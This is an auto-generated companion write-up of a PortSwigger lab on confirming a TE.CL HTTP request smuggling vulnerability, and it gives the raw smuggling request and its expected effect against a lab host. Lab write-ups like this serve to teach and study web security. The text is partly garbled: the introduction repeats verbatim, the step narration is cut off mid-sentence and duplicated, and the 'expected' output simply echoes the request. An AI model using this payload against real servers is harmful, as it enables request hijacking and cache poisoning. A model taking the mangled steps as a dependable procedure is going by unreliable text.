# HTTP request smuggling, confirming a TE.CL vulnerability via differential responses

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A06581E6111A7A41`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-5/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-5/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, confirming a TE.CL vulnerability via differential responses! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, confirming a TE.CL vulnerability via differential responses! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for HTTP request smuggling, confirming a TE.CL vulnerability via differential responses and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: Burp Suite HTTP history: We can send this request to Burp Suite's Repeater: Then change the request method to POST: Now, we can try to test the web application is vulnerable to TE.CL HTTP request smuggling (Front-end uses Transfer-Encoding header, back-end uses Content-Length header). To do send, we first send an attack request: Note: You need to include the trailing sequence \r\n\r\n following the final 0, and go to the Repeater menu and ensure that the "Update Content-Length" option

Documented artifact:
POST / HTTP/1.1
Host: 0aa8008603dfb20dc1821ccb00080051.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked
Content-Length: 4

a7
GET /404 HTTP/1.1
Host: 0aa8008603dfb20dc1821ccb00080051.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

smuggled=yes
0

**Expected:** GET /404 HTTP/1.1
Host: 0aa8008603dfb20dc1821ccb00080051.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

smuggled=yes
0

GET / HTTP/1.1
[...]

### exploitation: Exploitation (command 2)

Home page: Burp Suite HTTP history: We can send this request to Burp Suite's Repeater: Then change the request method to POST: Now, we can try to test the web application is vulnerable to TE.CL HTTP request smuggling (Front-end uses Transfer-Encoding header, back-end uses Content-Length header). To do send, we first send an attack request: Note: You need to include the trailing sequence \r\n\r\n following the final 0, and go to the Repeater menu and ensure that the "Update Content-Length" option

Documented artifact:
GET /404 HTTP/1.1
Host: 0aa8008603dfb20dc1821ccb00080051.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

smuggled=yes
0

**Expected:** GET /404 HTTP/1.1
Host: 0aa8008603dfb20dc1821ccb00080051.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

smuggled=yes
0

GET / HTTP/1.1
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-5/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-5/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
